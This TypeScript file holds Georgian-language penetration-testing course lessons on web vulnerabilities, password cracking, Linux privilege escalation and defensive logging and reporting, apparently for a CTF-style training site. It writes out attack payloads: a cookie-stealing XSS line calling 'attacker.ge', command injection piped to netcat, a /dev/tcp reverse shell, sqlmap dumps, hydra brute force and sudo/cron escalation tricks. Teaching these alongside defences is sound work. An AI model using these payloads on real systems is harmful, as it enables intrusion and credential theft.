import { b, type Module } from "./types";

export const theoryB: Module[] = [
  {
    id: "web",
    title: "ვებ-უსაფრთხოება",
    subtitle: "OWASP, SQLi, XSS, IDOR, LFI და command injection",
    icon: "globe",
    lessons: [
      {
        id: "web-owasp",
        title: "OWASP Top 10 მიმოხილვა",
        minutes: 7,
        blocks: [
          b.p("**OWASP Top 10** არის ვებ-აპლიკაციების ყველაზე გავრცელებული სისუსტეების სია. ის ყველა პენტესტერისა და დეველოპერის საერთო ენაა."),
          b.ul(
            "**Broken Access Control** — მომხმარებელი ხედავს/აკეთებს იმას, რაც არ ეკუთვნის (IDOR, /admin ღიაა).",
            "**Cryptographic Failures** — სუსტი ან საერთოდ არარსებული დაშიფვრა, პაროლები ღია ტექსტად.",
            "**Injection** — SQL, command, LDAP, XSS. მომხმარებლის მონაცემი ბრძანებად ითვლება.",
            "**Insecure Design** — პრობლემა ლოგიკაშია, არა კოდში.",
            "**Security Misconfiguration** — ნაგულისხმევი პაროლები, debug რეჟიმი, ღია დირექტორიები.",
            "**Vulnerable Components** — ძველი ბიბლიოთეკები ცნობილი CVE-ებით.",
            "**Authentication Failures** — სუსტი პაროლის პოლიტიკა, brute force-ის დაცვის არქონა.",
            "**Integrity Failures** — დაუდასტურებელი განახლებები და სერიალიზაცია.",
            "**Logging & Monitoring Failures** — შეტევა მოხდა და არავის უნახავს.",
            "**SSRF** — სერვერი სხვის მაგივრად გზავნის მოთხოვნებს შიდა ქსელში.",
          ),
          b.tip("ყოველ ახალ საიტზე იკითხე: „სად მიიღებს აპლიკაცია ჩემგან მონაცემს და სად გამოიყენებს მას?“ — ეს არის შეტევის წერტილი."),
        ],
      },
      {
        id: "web-sqli",
        title: "SQL Injection",
        minutes: 10,
        blocks: [
          b.p("SQLi ხდება, როცა მომხმარებლის შეყვანა პირდაპირ ჩაიწერება SQL მოთხოვნაში. ასეთ დროს შეგვიძლია მოთხოვნის ლოგიკის შეცვლა."),
          b.h("დაუცველი კოდი"),
          b.code(String.raw`
$q = "SELECT * FROM users WHERE user='" . $_POST['user'] . "' AND pass='" . $_POST['pass'] . "'";
`),
          b.p("თუ ველში ჩავწერთ `admin' -- -`, მოთხოვნა ხდება:"),
          b.code(String.raw`SELECT * FROM users WHERE user='admin' -- -' AND pass=''`),
          b.p("`-- -` ხდის დანარჩენს კომენტარად და პაროლის შემოწმება უბრალოდ აღარ სრულდება."),
          b.h("გავრცელებული პეილოუდები"),
          b.code(String.raw`
' OR 1=1-- -                     # ავტორიზაციის გვერდის გვერდის ავლა
' ORDER BY 3-- -                 # სვეტების რაოდენობის დადგენა
' UNION SELECT 1,2,3-- -         # მონაცემების გამოტანა UNION-ით
' UNION SELECT user,pass,3 FROM users-- -
`),
          b.h("sqlmap"),
          b.code(String.raw`
sqlmap -u "http://site/item.php?id=1" --batch --dbs
sqlmap -u "http://site/item.php?id=1" -D shop -T users --dump
`),
          b.h("დაცვა"),
          b.p("**Prepared statements (პარამეტრიზებული მოთხოვნები)** — მონაცემი არასდროს ერევა კოდში. ORM-ი ასევე იცავს, თუ სწორად გამოიყენება. პაროლები უნდა ინახებოდეს ჰეშად (bcrypt/argon2)."),
          b.warn("sqlmap ხმაურიანია და ლოგებში კვალს ტოვებს. ნებართვის გარეშე არასდროს!"),
        ],
      },
      {
        id: "web-xss",
        title: "XSS — Cross-Site Scripting",
        minutes: 8,
        blocks: [
          b.p("XSS-ის დროს თავდამსხმელი ვებგვერდში ათავსებს JavaScript-ს, რომელიც **მსხვერპლის ბრაუზერში** სრულდება საიტის სახელით."),
          b.h("სამი ტიპი"),
          b.ul(
            "**Reflected** — პეილოუდი URL-შია და პასუხში მაშინვე აირეკლება. თავდამსხმელი მსხვერპლს ბმულს უგზავნის.",
            "**Stored** — პეილოუდი ბაზაში ინახება (კომენტარი, პროფილი) და ყველა ვიზიტორზე მუშაობს. ყველაზე საშიში.",
            "**DOM-based** — ხარვეზი თვით JS კოდშია (`innerHTML`, `location.hash`).",
          ),
          b.code(String.raw`
<script>alert(1)</script>
<img src=x onerror=alert(1)>
"><svg onload=alert(1)>
<script>fetch('https://attacker.ge/?c='+document.cookie)</script>
`),
          b.p("ბოლო მაგალითი ცოცხალი სესიის cookie-ს იპარავს. თუ cookie-ს აქვს **HttpOnly** ალამი, JavaScript-ს მისი წაკითხვა არ შეუძლია — ერთ-ერთი მნიშვნელოვანი დაცვა."),
          b.h("დაცვა"),
          b.ul(
            "გამოტანისას **output encoding**: `<` → `&lt;`.",
            "Content-Security-Policy header.",
            "მიმდინარე ფრეიმვორკებში (React) ავტომატური escape — ფრთხილად `dangerouslySetInnerHTML`-თან.",
            "Cookie-ზე `HttpOnly`, `Secure`, `SameSite`.",
          ),
        ],
      },
      {
        id: "web-idor",
        title: "IDOR და Broken Access Control",
        minutes: 6,
        blocks: [
          b.p("**IDOR** (Insecure Direct Object Reference) — სერვერი არ ამოწმებს, ეკუთვნის თუ არა მოთხოვნილი ობიექტი მომხმარებელს."),
          b.code(String.raw`
GET /api/orders?id=1001      ← ჩემი შეკვეთა
GET /api/orders?id=1002      ← სხვისი შეკვეთა? თუ ჩანს — IDOR
GET /profile/edit?user=55    → user=56 ?
`),
          b.p("შეამოწმე: რიცხვითი ID-ები, UUID-ები, ფაილების სახელები, hidden ველები, JWT-ის შიგთავსი. ასევე — ჩვეულებრივი მომხმარებელი თუ ხსნის `/admin`-ს პირდაპირი URL-ით."),
          b.ul(
            "**Horizontal** — იმავე დონის სხვა მომხმარებლის მონაცემები.",
            "**Vertical** — უფრო მაღალი როლის ფუნქციები (admin).",
          ),
          b.tip("Burp Suite-ის **Repeater** და **Intruder** ამ ტიპის შემოწმებებისთვისაა იდეალური: ერთი მოთხოვნა → ბევრი ID."),
          b.h("დაცვა"),
          b.p("ყოველ მოთხოვნაზე სერვერის მხარეს შეამოწმე: „ეს მომხმარებელი არის ამ რესურსის მფლობელი?“. ფარული ან რთული ID არ ცვლის ამ წესს."),
        ],
      },
      {
        id: "web-lfi-cmdi",
        title: "LFI და Command Injection",
        minutes: 9,
        blocks: [
          b.h("Local File Inclusion / Path Traversal"),
          b.p("როცა აპლიკაცია ფაილის სახელს პარამეტრიდან იღებს და არ ამოწმებს, `../` გვაძლევს საქაღალდიდან გასვლის საშუალებას."),
          b.code(String.raw`
GET /download?file=report.pdf
GET /download?file=../../../../etc/passwd
GET /page?lang=....//....//etc/passwd        # ფილტრის გვერდის ავლა
`),
          b.p("სასარგებლო ფაილები: `/etc/passwd`, `/home/<user>/.ssh/id_rsa`, `/var/log/apache2/access.log`, აპლიკაციის კონფიგურაცია (`config.php`, `.env`)."),
          b.h("Command Injection"),
          b.p("თუ აპლიკაცია OS ბრძანებას აწყობს მომხმარებლის მონაცემით (`ping` ფორმა), შეგვიძლია მეორე ბრძანების მიმატება:"),
          b.code(String.raw`
ping -c 1 8.8.8.8; id
ping -c 1 8.8.8.8 && cat /etc/passwd
ping -c 1 $(whoami)
ping -c 1 8.8.8.8 | nc attacker 4444
`),
          b.ul(
            "გამყოფები: `;`  `&&`  `||`  `|`  `` ` ` ``  `$( )`",
            "ბრმა (blind) შემთხვევაში: `sleep 5` ან DNS/HTTP callback.",
          ),
          b.h("დაცვა"),
          b.p("ფაილის სახელებზე — whitelist და `realpath` შემოწმება. ბრძანებებზე — საერთოდ არ გამოიძახო shell; გამოიყენე API/ბიბლიოთეკა ან არგუმენტების მასივი."),
          b.warn("ამ ორ სისუსტეს ხშირად თან ახლავს სრული კომპრომეტაცია: ფაილის წაკითხვა → გასაღებები → SSH წვდომა."),
        ],
      },
    ],
  },
  {
    id: "crypto",
    title: "პაროლები და კრიპტოგრაფია",
    subtitle: "ჰეშები, გატეხვა, კოდირებები და დაშიფვრა",
    icon: "key",
    lessons: [
      {
        id: "crypto-hash",
        title: "ჰეშირება vs დაშიფვრა vs კოდირება",
        minutes: 7,
        blocks: [
          b.p("ეს სამი ცნება ყველაზე ხშირად ერევა ერთმანეთში და გამოცდაზეც ხშირად ჩნდება."),
          b.ul(
            "**კოდირება (Encoding)** — ფორმატის შეცვლა, გასაღები არ არის. Base64, URL encoding, hex. **უსაფრთხოება არ არის!**",
            "**დაშიფვრა (Encryption)** — შექცევადია გასაღებით. AES (სიმეტრიული), RSA (ასიმეტრიული).",
            "**ჰეშირება (Hashing)** — ცალმხრივი ფუნქცია: ტექსტიდან ჰეში, ჰეშიდან ტექსტი — უკან არა. MD5, SHA-1, SHA-256, bcrypt.",
          ),
          b.h("ჰეშის ამოცნობა"),
          b.code(String.raw`
32 სიმბოლო hex   → MD5       5f4dcc3b5aa765d61d8327deb882cf99
40 სიმბოლო hex   → SHA-1
64 სიმბოლო hex   → SHA-256
$2y$10$...       → bcrypt
$6$salt$...      → SHA-512 crypt (Linux /etc/shadow)
`),
          b.p("**Salt** — შემთხვევითი დანამატი, რომელიც ერთი და იგივე პაროლისგან განსხვავებულ ჰეშს ქმნის და rainbow table-ებს აჩერებს."),
          b.tip("პაროლის შესანახად გამოიყენეთ **bcrypt, scrypt ან argon2** — ისინი განზრახ ნელია. MD5/SHA-1 პაროლებისთვის აღარ ვარგა."),
          b.code(String.raw`
echo -n "password" | md5sum
echo -n "password" | sha256sum
hashid 5f4dcc3b5aa765d61d8327deb882cf99
`),
        ],
      },
      {
        id: "crypto-cracking",
        title: "პაროლების გატეხვა",
        minutes: 8,
        blocks: [
          b.p("ჰეშიდან პაროლის „გატეხვა“ ნიშნავს მილიონობით კანდიდატის ჰეშირებას და შედარებას. ამიტომ სუსტი პაროლი წამებში ვარდება."),
          b.h("ძირითადი ხელსაწყოები"),
          b.code(String.raw`
# John the Ripper
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt

# Hashcat (GPU)
hashcat -m 0 hashes.txt rockyou.txt          # 0 = MD5
hashcat -m 1800 shadow.txt rockyou.txt       # 1800 = sha512crypt

# ონლაინ სერვისებზე brute force
hydra -l admin -P rockyou.txt ssh://10.10.11.42
`),
          b.h("wordlist-ები"),
          b.p("`rockyou.txt` — 14 მილიონი რეალური გაჟონილი პაროლი. Kali-ზე `/usr/share/wordlists/rockyou.txt.gz`. ვარჯიშისთვის ეს თითქმის ყოველთვის საკმარისია."),
          b.h("რატომ ვარდება პაროლი"),
          b.ul(
            "მოკლეა, ლექსიკონის სიტყვაა (`tbilisi123`, `Qwerty1!`).",
            "იგივე პაროლი რამდენიმე ადგილას გამოიყენება (credential stuffing).",
            "ჰეში უსარგებლოდ სწრაფია და salt არ არის.",
          ),
          b.warn("hydra-თი ცოცხალ სერვისზე ბრუტფორსი ხმაურიანია და ანგარიშებს ბლოკავს. HTB-ზე ხშირად ეს მოსალოდნელი გზა არ არის — ჯერ ენუმერაცია!"),
        ],
      },
      {
        id: "crypto-encodings",
        title: "Base64, Hex, ROT13, XOR",
        minutes: 6,
        blocks: [
          b.p("CTF-ებში და რეალობაშიც ხშირად ვხვდებით „დამალულ“ ტექსტს, რომელიც უბრალოდ კოდირებულია."),
          b.code(String.raw`
echo "R0VPe3Rlc3R9" | base64 -d        # Base64 → ტექსტი
echo -n "test" | base64                # ტექსტი → Base64
echo "47454f" | xxd -r -p              # Hex → ტექსტი
echo "Uryyb" | tr 'A-Za-z' 'N-ZA-Mn-za-m'   # ROT13
`),
          b.ul(
            "**Base64** — სიმბოლოები A–Z a–z 0–9 + / და ხშირად ბოლოში `=`.",
            "**Hex** — 0–9 და a–f.",
            "**ROT13 / Caesar** — ასოების წანაცვლება ანბანში.",
            "**XOR** — ბიტური ოპერაცია; იგივე გასაღებით ორჯერ XOR ორიგინალს აბრუნებს.",
          ),
          b.tip("CyberChef (ბრაუზერში) — „შვეიცარიული დანა“ მსგავსი ამოცანებისთვის; მისი **Magic** ფუნქცია ხშირად თავად ხვდება კოდირებას."),
          b.info("ამ საიტზე გაქვს ლაბი **„შიფრები“**, სადაც ეს ყველაფერი ტერმინალში უნდა დაამუშაო."),
        ],
      },
    ],
  },
  {
    id: "privesc",
    title: "Privilege Escalation",
    subtitle: "sudo, SUID, cron და ჭურვები",
    icon: "crown",
    lessons: [
      {
        id: "privesc-sudo-suid",
        title: "sudo და SUID",
        minutes: 8,
        blocks: [
          b.p("პირველი წვდომა ჩვეულებრივ დაბალი უფლებებისაა (`www-data`, `marko`). მიზანია **root**. პირველი, რასაც ვამოწმებთ, არის `sudo -l` და SUID ფაილები."),
          b.code(String.raw`
sudo -l
id
find / -perm -4000 -type f 2>/dev/null
`),
          b.h("sudo -l მაგალითი"),
          b.code(String.raw`
User marko may run the following commands on lamenest:
    (root) NOPASSWD: /usr/bin/find
`),
          b.p("`find`-ს აქვს `-exec` პარამეტრი, რომელიც ნებისმიერ ბრძანებას უშვებს. რადგან root-ის სახელით გავუშვით, ბრძანებაც root-ის სახელით შესრულდება:"),
          b.code(String.raw`sudo find . -exec /bin/sh \; -quit`),
          b.h("GTFOBins"),
          b.p("**gtfobins.github.io** — სია ბინარებისა (`vim`, `find`, `awk`, `less`, `python`, `tar`...) და მათი გამოყენების ხერხებისა, როცა sudo/SUID-ით გვაქვს ხელმისაწვდომი."),
          b.ul(
            "`sudo vim -c ':!/bin/sh'`",
            "`sudo awk 'BEGIN {system(\"/bin/sh\")}'`",
            "`sudo python3 -c 'import os; os.system(\"/bin/sh\")'`",
          ),
          b.tip("ყოველ ახალ ბინარს, რომელსაც sudo-ში ხედავ, ჯერ GTFOBins-ზე მოძებნე."),
        ],
      },
      {
        id: "privesc-cron",
        title: "Cron და ჩაწერადი სკრიპტები",
        minutes: 7,
        blocks: [
          b.p("**Cron** დროის მიხედვით ამოცანებს უშვებს. თუ root-ის cron სკრიპტს ჩვეულებრივი მომხმარებელი შეცვლის, ჩვენი კოდი root-ის სახელით შესრულდება."),
          b.code(String.raw`
cat /etc/crontab
# m h dom mon dow user  command
*/1 * * * * root /opt/backup.sh

ls -l /opt/backup.sh
-rwxrwxrwx 1 root root 94 Nov 12 09:20 /opt/backup.sh
`),
          b.p("`rwxrwxrwx` — ნებისმიერს შეუძლია ჩაწერა. ვამატებთ ხაზს, რომელიც bash-ს SUID-ს მიანიჭებს:"),
          b.code(String.raw`
echo 'chmod u+s /bin/bash' >> /opt/backup.sh
# ერთ წუთში cron გაუშვებს
ls -l /bin/bash        # -rwsr-xr-x
bash -p                # -p ნიშნავს: შეინარჩუნე effective UID
whoami                 # root
`),
          b.h("კიდევ რა უნდა შეამოწმო"),
          b.ul(
            "`/etc/cron.d/`, `/etc/cron.daily/`, `crontab -l`.",
            "სკრიპტში გამოძახებული პროგრამები **სრული გზის გარეშე** (PATH hijacking).",
            "wildcard-ები `tar *` ტიპის ბრძანებებში.",
            "`pspy` — ხელსაწყო, რომელიც root-ის უჩინარ პროცესებს აჩვენებს.",
          ),
        ],
      },
      {
        id: "privesc-shells",
        title: "Reverse shell და TTY",
        minutes: 8,
        blocks: [
          b.p("**Reverse shell** — სამიზნე თვითონ უკავშირდება შენს მანქანას და გაძლევს ბრძანებების ხაზს. გამოიყენება, როცა სამიზნეზე ბრძანების შესრულება შეგიძლია (command injection), მაგრამ ინტერაქტიულ ტერმინალს ვერ იღებ."),
          b.code(String.raw`
# შენთან (მსმენელი)
nc -lvnp 4444

# სამიზნეზე
bash -i >& /dev/tcp/10.10.14.7/4444 0>&1
`),
          b.p("**Bind shell** საპირისპიროა: სამიზნე პორტს ხსნის და შენ უკავშირდები. ნაკლებად გამოიყენება firewall-ების გამო."),
          b.h("shell-ის გაუმჯობესება"),
          b.code(String.raw`
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
# Ctrl+Z, შემდეგ შენთან:
stty raw -echo; fg
`),
          b.p("ამის შემდეგ გაქვს ისრები, Tab-ი, Ctrl+C და `sudo`/`su` სწორად მუშაობს."),
          b.tip("revshells.com — პეილოუდების გენერატორი. ოღონდ ისწავლე, რას აკეთებს ყოველი ხაზი, და არა მხოლოდ დააკოპირო."),
          b.warn("Reverse shell-ს სჭირდება შენი IP. HTB-ზე ეს VPN ინტერფეისია (`tun0`) და არა `eth0`."),
        ],
      },
    ],
  },
  {
    id: "defense",
    title: "დაცვა და ანგარიშგება",
    subtitle: "ლოგები, hardening და პროფესიონალური report",
    icon: "eye",
    lessons: [
      {
        id: "def-logs",
        title: "ლოგები და აღმოჩენა",
        minutes: 7,
        blocks: [
          b.p("**Blue team**-ის მთავარი იარაღია ლოგები. ყველა შეტევა რაღაც კვალს ტოვებს — საკითხია, ვუყურებთ თუ არა."),
          b.h("ძირითადი ლოგები (Linux)"),
          b.ul(
            "`/var/log/auth.log` — შესვლები, sudo, SSH.",
            "`/var/log/syslog` — სისტემური მოვლენები.",
            "`/var/log/apache2/access.log`, `error.log` — ვებ მოთხოვნები.",
            "`last`, `lastb`, `journalctl` — შესვლების ისტორია.",
          ),
          b.h("შეტევის ნიშნები auth.log-ში"),
          b.code(String.raw`
Nov 20 03:14:07 srv sshd[991]: Failed password for root from 185.220.101.4 port 40112 ssh2
Nov 20 03:14:08 srv sshd[991]: Failed password for root from 185.220.101.4 port 40114 ssh2
... (ასობით ხაზი)
Nov 20 03:21:55 srv sshd[1204]: Accepted password for admin from 185.220.101.4 port 51320 ssh2
`),
          b.p("ბევრი წარუმატებელი, შემდეგ ერთი წარმატებული იმავე IP-დან — კლასიკური **brute force-ის წარმატება**."),
          b.ul(
            "**SIEM** (Splunk, Wazuh, ELK) — ლოგების ცენტრალიზებული ანალიზი.",
            "**IDS/IPS** (Snort, Suricata) — ქსელური შეტევების აღმოჩენა.",
            "**EDR** — ბოლო წერტილებზე (კომპიუტერებზე) აქტივობის მონიტორინგი.",
          ),
        ],
      },
      {
        id: "def-hardening",
        title: "დაცვის საფუძვლები (Hardening)",
        minutes: 6,
        blocks: [
          b.p("ყველა ლაბში ნანახი სისუსტე გადაწყვეტადია. აი, საფუძვლები:"),
          b.ul(
            "**პაროლები** — უნიკალური, გრძელი, მენეჯერით; **MFA** ყველგან, სადაც შეიძლება.",
            "**განახლებები** — პაჩები დროულად (ვერსიები = CVE).",
            "**მინიმალური პრივილეგიები** — sudo მხოლოდ საჭირო ბრძანებებზე; არავითარი `chmod 777`.",
            "**SSH** — გასაღებები პაროლის მაგივრად, `PermitRootLogin no`, fail2ban.",
            "**Firewall** — მხოლოდ საჭირო პორტები.",
            "**FTP anonymous** — გამორთე. ბექაპები ღია საქაღალდეში არ ინახო.",
            "**ვებ** — prepared statements, input validation, CSP, access control სერვერზე.",
            "**ლოგები** — ცენტრალიზებული შენახვა და ალერტები.",
          ),
          b.code(String.raw`
# /etc/ssh/sshd_config
PermitRootLogin no
PasswordAuthentication no
MaxAuthTries 3
`),
          b.tip("Defense in depth — ერთი დაცვა არასდროს არის საკმარისი. წარმოიდგინე ხახვი: ფენები."),
        ],
      },
      {
        id: "def-report",
        title: "პროფესიონალური ანგარიში",
        minutes: 5,
        blocks: [
          b.p("პენტესტი ანგარიშით მთავრდება. კლიენტი ჰაკინგს არ იხდის — **იხდის იმაში, რომ გაიგოს, რა გამოსწორდეს**."),
          b.h("სტრუქტურა"),
          b.ul(
            "**Executive summary** — 1 გვერდი არატექნიკური ენით: რისკის დონე და მთავარი დასკვნები.",
            "**Scope და მეთოდოლოგია** — რა შეამოწმეთ და როგორ.",
            "**Findings** — თითოეულზე: სახელი, სიმძიმე (CVSS), აღწერა, **გამეორების ნაბიჯები**, სკრინშოტები, გამოსწორება.",
            "**დასკვნა და რეკომენდაციები** — პრიორიტეტებით.",
          ),
          b.h("CVSS სიმძიმე"),
          b.code(String.raw`
0.1 – 3.9   Low
4.0 – 6.9   Medium
7.0 – 8.9   High
9.0 – 10.0  Critical
`),
          b.tip("თითოეული finding ისე დაწერე, რომ დეველოპერმა 10 წუთში გაიმეოროს და 1 საათში გამოასწოროს."),
        ],
      },
    ],
  },
];
